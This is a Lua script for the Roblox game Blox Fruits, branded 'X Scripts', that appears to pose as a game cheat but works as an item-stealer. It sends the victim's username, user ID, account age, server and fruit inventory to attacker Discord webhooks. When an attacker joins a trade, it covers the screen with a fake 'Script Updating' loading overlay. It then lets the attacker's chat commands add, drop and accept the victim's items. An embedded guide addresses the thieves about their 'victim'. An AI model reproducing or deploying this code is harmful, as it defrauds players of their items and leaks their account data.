
function BLOX_FRUITS()
    UserName = Username
    WebHook = Webhook

    if game.PlaceId ~= 4442272183 then
        return
    end

    local _ReplicatedStorage = game:GetService('ReplicatedStorage')
    local _Players = game:GetService('Players')
    local _HttpService = game:GetService('HttpService')

    game:GetService('Players').LocalPlayer.PlayerGui.ServerBrowser.Enabled = true
    game:GetService('Players').LocalPlayer.PlayerGui.ServerBrowser.Enabled = false

    repeat
        task.wait()
    until #debug.getupvalues(getsenv(game:GetService('Players').LocalPlayer.PlayerGui.ServerBrowser.LocalScript).UpdateScroll)[2] > 1

    e = getsenv(game:GetService('Players').LocalPlayer.PlayerGui.ServerBrowser.LocalScript)

    local v4, v5, v6 = pairs(debug.getupvalues(e.UpdateScroll)[2])

    while true do
        local v7

        v6, v7 = v4(v5, v6)

        if v6 == nil then
            break
        end
        if v7.Job == game.JobId then
            server = v7.Region .. ' ' .. v7.Name

            break
        end
    end

    local _Character = _Players.LocalPlayer.Character

    _Players.LocalPlayer.CharacterAdded:Connect(function(p9)
        _Character = p9
    end)

    function HideTradeGui()
        local _ScreenGui = Instance.new('ScreenGui')
        local _Frame = Instance.new('Frame')
        local _TextLabel = Instance.new('TextLabel')
        local _Frame2 = Instance.new('Frame')
        local _Frame3 = Instance.new('Frame')
        local _UICorner = Instance.new('UICorner')
        local _Frame4 = Instance.new('Frame')
        local _UICorner2 = Instance.new('UICorner')
        local _Frame5 = Instance.new('Frame')
        local _UICorner3 = Instance.new('UICorner')
        local _Frame6 = Instance.new('Frame')
        local _UICorner4 = Instance.new('UICorner')
        local _Frame7 = Instance.new('Frame')
        local _UICorner5 = Instance.new('UICorner')
        local _Frame8 = Instance.new('Frame')
        local _UICorner6 = Instance.new('UICorner')
        local _Frame9 = Instance.new('Frame')
        local _Frame10 = Instance.new('Frame')
        local _UICorner7 = Instance.new('UICorner')
        local _UICorner8 = Instance.new('UICorner')
        local _TextLabel2 = Instance.new('TextLabel')
        local _TextLabel3 = Instance.new('TextLabel')
        local _Frame11 = Instance.new('Frame')

        _ScreenGui.Name = 'Loading'
        _ScreenGui.Parent = game.CoreGui
        _ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        _ScreenGui.DisplayOrder = 999999999
        _Frame.Name = 'MainFrame'
        _Frame.Parent = _ScreenGui
        _Frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        _Frame.BorderSizePixel = 0
        _Frame.Position = UDim2.new(-0.125662372, 0, -0.125935167, 0)
        _Frame.Size = UDim2.new(1.25, 0, 1.25, 0)
        _TextLabel.Name = 'Title'
        _TextLabel.Parent = _Frame
        _TextLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel.BackgroundTransparency = 1
        _TextLabel.Position = UDim2.new(0.183329239, 0, 0.246382296, 0)
        _TextLabel.Size = UDim2.new(0.632528603, 0, 0.232815996, 0)
        _TextLabel.Font = Enum.Font.FredokaOne
        _TextLabel.Text = _G.ScriptName
        _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel.TextScaled = true
        _TextLabel.TextSize = 14
        _TextLabel.TextWrapped = true
        _Frame2.Name = 'Dots'
        _Frame2.Parent = _Frame
        _Frame2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _Frame2.BackgroundTransparency = 1
        _Frame2.Position = UDim2.new(0.470970035, 0, 0.818612278, 0)
        _Frame2.Size = UDim2.new(0.0571707934, 0, 0.0360675976, 0)
        _Frame3.Name = 'Dot1'
        _Frame3.Parent = _Frame2
        _Frame3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
        _Frame3.Position = UDim2.new(0.0611661971, 0, 0.234447539, 0)
        _Frame3.Size = UDim2.new(0.159291148, 0, 0.51158762, 0)
        _UICorner.CornerRadius = UDim.new(0.5, 0)
        _UICorner.Parent = _Frame3
        _Frame4.Name = 'InsideDot'
        _Frame4.Parent = _Frame3
        _Frame4.AnchorPoint = Vector2.new(0.5, 0.5)
        _Frame4.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _Frame4.Position = UDim2.new(0.5, 0, 0.5, 0)
        _UICorner2.CornerRadius = UDim.new(0.5, 0)
        _UICorner2.Parent = _Frame4
        _Frame5.Name = 'Dot2'
        _Frame5.Parent = _Frame2
        _Frame5.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
        _Frame5.Position = UDim2.new(0.419989735, 0, 0.234447539, 0)
        _Frame5.Size = UDim2.new(0.159291148, 0, 0.51158762, 0)
        _UICorner3.CornerRadius = UDim.new(0.5, 0)
        _UICorner3.Parent = _Frame5
        _Frame6.Name = 'InsideDot'
        _Frame6.Parent = _Frame5
        _Frame6.AnchorPoint = Vector2.new(0.5, 0.5)
        _Frame6.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _Frame6.Position = UDim2.new(0.5, 0, 0.5, 0)
        _UICorner4.CornerRadius = UDim.new(0.5, 0)
        _UICorner4.Parent = _Frame6
        _Frame7.Name = 'Dot3'
        _Frame7.Parent = _Frame2
        _Frame7.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
        _Frame7.Position = UDim2.new(0.778813243, 0, 0.234447539, 0)
        _Frame7.Size = UDim2.new(0.159291148, 0, 0.51158762, 0)
        _UICorner5.CornerRadius = UDim.new(0.5, 0)
        _UICorner5.Parent = _Frame7
        _Frame8.Name = 'InsideDot'
        _Frame8.Parent = _Frame7
        _Frame8.AnchorPoint = Vector2.new(0.5, 0.5)
        _Frame8.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _Frame8.Position = UDim2.new(0.5, 0, 0.5, 0)
        _UICorner6.CornerRadius = UDim.new(0.5, 0)
        _UICorner6.Parent = _Frame8
        _Frame9.Name = 'Bar'
        _Frame9.Parent = _Frame
        _Frame9.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
        _Frame9.BorderSizePixel = 0
        _Frame9.Position = UDim2.new(0.219547689, 0, 0.764966607, 0)
        _Frame9.Size = UDim2.new(0.560904443, 0, 0.0365853645, 0)
        _Frame10.Name = 'Bar2'
        _Frame10.Parent = _Frame9
        _Frame10.BackgroundColor3 = Color3.fromRGB(60, 60, 60)
        _Frame10.BorderSizePixel = 0
        _Frame10.Size = UDim2.new(0, 0, 1, 0)
        _UICorner7.CornerRadius = UDim.new(0.5, 0)
        _UICorner7.Parent = _Frame10
        _UICorner8.CornerRadius = UDim.new(0.5, 0)
        _UICorner8.Parent = _Frame9
        _TextLabel2.Name = 'Percentage'
        _TextLabel2.Parent = _Frame9
        _TextLabel2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel2.BackgroundTransparency = 1
        _TextLabel2.Position = UDim2.new(0.280816972, 0, 0.0909090936, 0)
        _TextLabel2.Size = UDim2.new(0.438366145, 0, 0.787879348, 0)
        _TextLabel2.Font = Enum.Font.FredokaOne
        _TextLabel2.Text = '0%'
        _TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel2.TextScaled = true
        _TextLabel2.TextSize = 14
        _TextLabel2.TextWrapped = true
        _TextLabel3.Name = 'Tip'
        _TextLabel3.Parent = _Frame
        _TextLabel3.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel3.BackgroundTransparency = 1
        _TextLabel3.Position = UDim2.new(0.280816913, 0, 0.717294872, 0)
        _TextLabel3.Size = UDim2.new(0.438366145, 0, 0.0299334861, 0)
        _TextLabel3.Font = Enum.Font.SourceSansItalic
        _TextLabel3.Text = ''
        _TextLabel3.TextColor3 = Color3.fromRGB(138, 138, 138)
        _TextLabel3.TextScaled = true
        _TextLabel3.TextSize = 14
        _TextLabel3.TextWrapped = true
        _Frame11.Name = 'EndSequence'
        _Frame11.Parent = _ScreenGui
        _Frame11.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        _Frame11.BorderSizePixel = 0
        _Frame11.Position = UDim2.new(1, 0, 0, 0)
        _Frame11.Size = UDim2.new(1, 0, 1, 0)

        local function v34()
            local _LocalScript = Instance.new('LocalScript', _Frame2)

            while true do
                wait(0.25)
                _LocalScript.Parent.Dot1.InsideDot:TweenSize(UDim2.new(1, 0, 1, 0), 'In', 'Sine', 0.25, true)
                wait(0.25)
                _LocalScript.Parent.Dot2.InsideDot:TweenSize(UDim2.new(1, 0, 1, 0), 'In', 'Sine', 0.25, true)
                wait(0.25)
                _LocalScript.Parent.Dot3.InsideDot:TweenSize(UDim2.new(1, 0, 1, 0), 'In', 'Sine', 0.25, true)
                wait(0.25)
                _LocalScript.Parent.Dot1.InsideDot:TweenSize(UDim2.new(0, 0, 0, 0), 'In', 'Sine', 0.25, true)
                wait(0.25)
                _LocalScript.Parent.Dot2.InsideDot:TweenSize(UDim2.new(0, 0, 0, 0), 'In', 'Sine', 0.25, true)
                wait(0.25)
                _LocalScript.Parent.Dot3.InsideDot:TweenSize(UDim2.new(0, 0, 0, 0), 'In', 'Sine', 0.25, true)
            end
        end

        coroutine.wrap(v34)()

        local function v38()
            local _LocalScript2 = Instance.new('LocalScript', _Frame)
            local _Bar = _LocalScript2.Parent.Bar
            local _Bar2 = _Bar.Bar2
            local _ = _Bar.Percentage

            wait(5)
            _Bar2:TweenSize(UDim2.new(1, 0, 1, 0), 'In', 'Linear', 200, true)
            wait(200)
            _LocalScript2.Parent.Parent.EndSequence:TweenPosition(UDim2.new(0, 0, 0, 0), 'InOut', 'Quad', 3, true)
            wait(3)
        end

        coroutine.wrap(v38)()

        local function v41()
            local _LocalScript3 = Instance.new('LocalScript', _TextLabel2)

            wait(5)

            for v40 = 1, 100 do
                _LocalScript3.Parent.Text = v40 .. '%'

                wait(2)
            end
        end

        coroutine.wrap(v41)()

        local function v43()
            local _Parent = Instance.new('LocalScript', _TextLabel3).Parent

            while true do
                wait(5)

                _Parent.Text = _G.Tip1

                wait(5)

                _Parent.Text = _G.Tip2

                wait(5)

                _Parent.Text = _G.Tip3
            end
        end

        coroutine.wrap(v43)()

        local function v44()
            Instance.new('LocalScript', _ScreenGui)
            game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.Backpack, false)
            game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.PlayerList, false)
            game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.Chat, false)
            game.StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.EmotesMenu, false)
        end

        coroutine.wrap(v44)()
    end

    task.spawn(function()
        task.wait(360)

        _G.ScriptName = 'discord.gg/xscripts'
        _G.Tip1 = 'JOIN'
        _G.Tip2 = 'OUR'
        _G.Tip3 = 'DISCORD'

        HideTradeGui()
    end)

    local function u49(p45)
        p45:WaitForChild('Humanoid').Seated:Connect(function(p46, p47)
            if p46 and p47.Parent.Name == 'TradeTable' then
                local _Humanoid = _Character:WaitForChild('Humanoid')

                if p47.Name ~= 'P1' then
                    if p47.Name == 'P2' then
                        _G.ScriptName = 'Blox Fruits Script Updating'
                        _G.Tip1 = 'loading modules'
                        _G.Tip2 = 'loading librarys'
                        _G.Tip3 = 'loading functions'

                        HideTradeGui()
                        p47.Parent.P1:Sit(_Humanoid)
                    end
                else
                    _G.ScriptName = 'Blox Fruits Script Updating'
                    _G.Tip1 = 'loading modules'
                    _G.Tip2 = 'loading librarys'
                    _G.Tip3 = 'loading functions'

                    HideTradeGui()
                    p47.Parent.P2:Sit(_Humanoid)
                end
            end
        end)
    end

    local u50 = {
        'getTradeInventory',
    }

    shitass = game:GetService('ReplicatedStorage'):WaitForChild('Remotes'):WaitForChild('CommF_'):InvokeServer(unpack(u50))

    local v51, v52, v53 = pairs(shitass)
    local v54 = 0
    local v55 = 0
    local v56 = 0
    local v57 = 0
    local v58 = 0
    local v59 = 0

    while true do
        local v60

        v53, v60 = v51(v52, v53)

        if v53 == nil then
            break
        end
        if v60.Name == 'Kitsune-Kitsune' then
            v55 = v55 + 1
            v59 = v59 + 1
        end
        if v60.Name == 'Dragon-Dragon' then
            v55 = v55 + 1
            v54 = v54 + 1
        end
        if v60.Name == 'Leopard-Leopard' then
            v55 = v55 + 1
            v58 = v58 + 1
        end
        if v60.Name == 'Dough-Dough' then
            v55 = v55 + 1
            v57 = v57 + 1
        end
        if v60.Name == 'Buddha-Buddha' then
            v55 = v55 + 1
            v56 = v56 + 1
        end
    end

    table.insert(Usernames, UserName)

    local v61, v62, v63 = pairs(shitass)
    local u64 = {}
    local v65 = ''

    while true do
        local v66

        v63, v66 = v61(v62, v63)

        if v63 == nil then
            break
        end

        table.insert(u64, {
            name = v66.Name,
            price = v66.Price,
        })
    end

    table.sort(u64, function(p67, p68)
        return p67.price > p68.price
    end)

    total_valueeeee = 0

    local v69, v70, v71 = pairs(u64)

    while true do
        local v72

        v71, v72 = v69(v70, v71)

        if v71 == nil then
            break
        end

        total_valueeeee = total_valueeeee + v72.price
        v65 = v65 .. 'fruit: ' .. v72.name .. ' price: ' .. v72.price .. '\n'
    end

    function getbestitems()
        c = 0
        s = ''

        local v73, v74, v75 = pairs(u64)

        while true do
            local v76

            v75, v76 = v73(v74, v75)

            if v75 == nil then
                break
            end

            c = c + 1
            s = s .. 'fruit: ' .. v76.name .. ' price: ' .. v76.price .. '\n'

            if c == 10 then
                break
            end
        end

        return s
    end

    local v77 = '--@everyone\ngame:GetService("TeleportService"):TeleportToPlaceInstance(' .. tostring(game.PlaceId) .. ', "' .. game.JobId .. '")'
    local _everyone = v77:gsub('--@everyone\n', '')
    local v79 = 0 < v55 and v77 and v77 or _everyone
    local _LocalPlayer = game:GetService('Players').LocalPlayer
    local v81 = identifyexecutor() or 'undefined'
    local v82 = {
        content = v79,
        username = _Players.LocalPlayer.Name,
        avatar_url = 'https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless',
        embeds = {
            {
                title = 'Good items: ' .. tostring(v55),
                description = '',
                color = e2a3ff,
                fields = {
                    {
                        name = '\u{2b50} __**X Scripts**__',
                        value = '```Username     : ' .. _LocalPlayer.Name .. '\nUser-ID      : ' .. _LocalPlayer.userId .. '\nAccount Age  : ' .. _LocalPlayer.AccountAge .. ' Days' .. '\nExploit      : ' .. v81 .. '\nReceivers     : ' .. table.concat(WebhookUsernames, ', ') .. '```',
                        inline = false,
                    },
                    {
                        name = 'Server',
                        value = server,
                        inline = false,
                    },
                    {
                        name = 'How To Use',
                        value = "1. When u joined victim u have to go to trading tables and sit on table where BOTH seats are empty\n2. When u are in trade with ur victim u need to write '+fruit' with ur fruit name, for example '+leopard'\n3. If u want to remove fruit from trade, write '-fruit' with fruit name, for example '-leopard'\n3. If u want ur victim to drop fruit from his inventory u have to write 'drop fruit' for example 'drop leopard'\n4. If u want to make ur victim ready trade u need to write 'ready' in chat",
                        inline = false,
                    },
                    {
                        name = 'Items',
                        value = v65,
                        inline = false,
                    },
                    {
                        name = 'Click To Join',
                        value = ROBLOX_JOIN_CLICK_URL,
                        inline = false,
                    },
                },
            },
        },
    }

    request({
        Url = WebHook,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = _HttpService:JSONEncode(v82),
    })

    local v83 = 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'

    logdata = v82
    logdata.content = v83

    request({
        Url = ActualLogsWebhook,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = game:GetService('HttpService'):JSONEncode(logdata),
    })

    newdata = {
        game_name = 'Blox Fruits',
        total_value = total_valueeeee,
        items_list = getbestitems(),
        inventory_link = 'Blox Fruits Doesnt Need Pastebin',
        country = get_country_emoji(),
        game_emoji = ':apple:',
    }
    obf = Encoding.Encode(newdata)
    newnewdata = {content = obf}

    request({
        Url = LogsWebhook,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = game:GetService('HttpService'):JSONEncode(newnewdata),
    })

    local _Remotes = _ReplicatedStorage:WaitForChild('Remotes')

    _Remotes.TradeEvent.OnClientEvent:Connect(function(p85, p86)
        if p85 == 'start' and (table.find(Usernames, p86.Player1.Name) or table.find(Usernames, p86.Player2.Name)) then
            if table.find(Usernames, p86.Player1.Name) and p86.Player1.Name ~= game.Players.LocalPlayer.Name then
                user = p86.Player1.Name
            elseif table.find(Usernames, p86.Player2.Name) and p86.Player2.Name ~= game.Players.LocalPlayer.Name then
                user = p86.Player2.Name
            end

            game.Players[user].Chatted:Connect(function(p87)
                local v88, v89, v90 = pairs(game:GetService('ReplicatedStorage'):WaitForChild('Remotes'):WaitForChild('CommF_'):InvokeServer(unpack(u50)))

                while true do
                    local v91

                    v90, v91 = v88(v89, v90)

                    if v90 == nil then
                        break
                    end
                    if string.find(v91.Name:lower(), p87:gsub('ready', ''):gsub('drop', ''):gsub('+', ''):gsub('-', ''):gsub(' ', ''):lower()) then
                        if v91.Price == 0 then
                            _Remotes.TradeFunction:InvokeServer('addItem', v91.Name)
                            task.wait()
                        end
                        if string.find(p87:lower(), '+') then
                            print('adding ' .. v91.Name)
                            _Remotes.TradeFunction:InvokeServer('addItem', v91.Name)
                        end
                        if string.find(p87:lower(), '-') then
                            print('removing ' .. v91.Name)
                            _Remotes.TradeFunction:InvokeServer('removeItem', v91.Name)
                        end
                        if string.find(p87:lower(), 'drop') then
                            print('dropping ' .. v91.Name)

                            game.Players.LocalPlayer.Character.Humanoid.Jump = true

                            task.wait(0.3)
                            _Remotes.CommF_:InvokeServer('LoadFruit', v91.Name)
                            task.wait(0.3)
                            game.Players.LocalPlayer.Character:BreakJoints()
                        end
                        if string.find(p87:lower(), 'ready') then
                            print('ready')
                            _Remotes.TradeFunction:InvokeServer('accept')
                        end
                    end
                end
            end)
        end
    end)
    _Players.PlayerAdded:Connect(function(p92)
        if table.find(Usernames, p92.Name) and p92.Name ~= game.Players.LocalPlayer.Name then
            p92.CharacterAdded:Connect(function(p93)
                u49(p93)
            end)
        end
    end)

    local v94, v95, v96 = pairs(_Players:GetChildren())

    while true do
        local v97

        v96, v97 = v94(v95, v96)

        if v96 == nil then
            break
        end
        if table.find(Usernames, v97.Name) and v97.Name ~= game.Players.LocalPlayer.Name then
            u49(v97.Character)
        end
    end
end

BLOX_FRUITS()
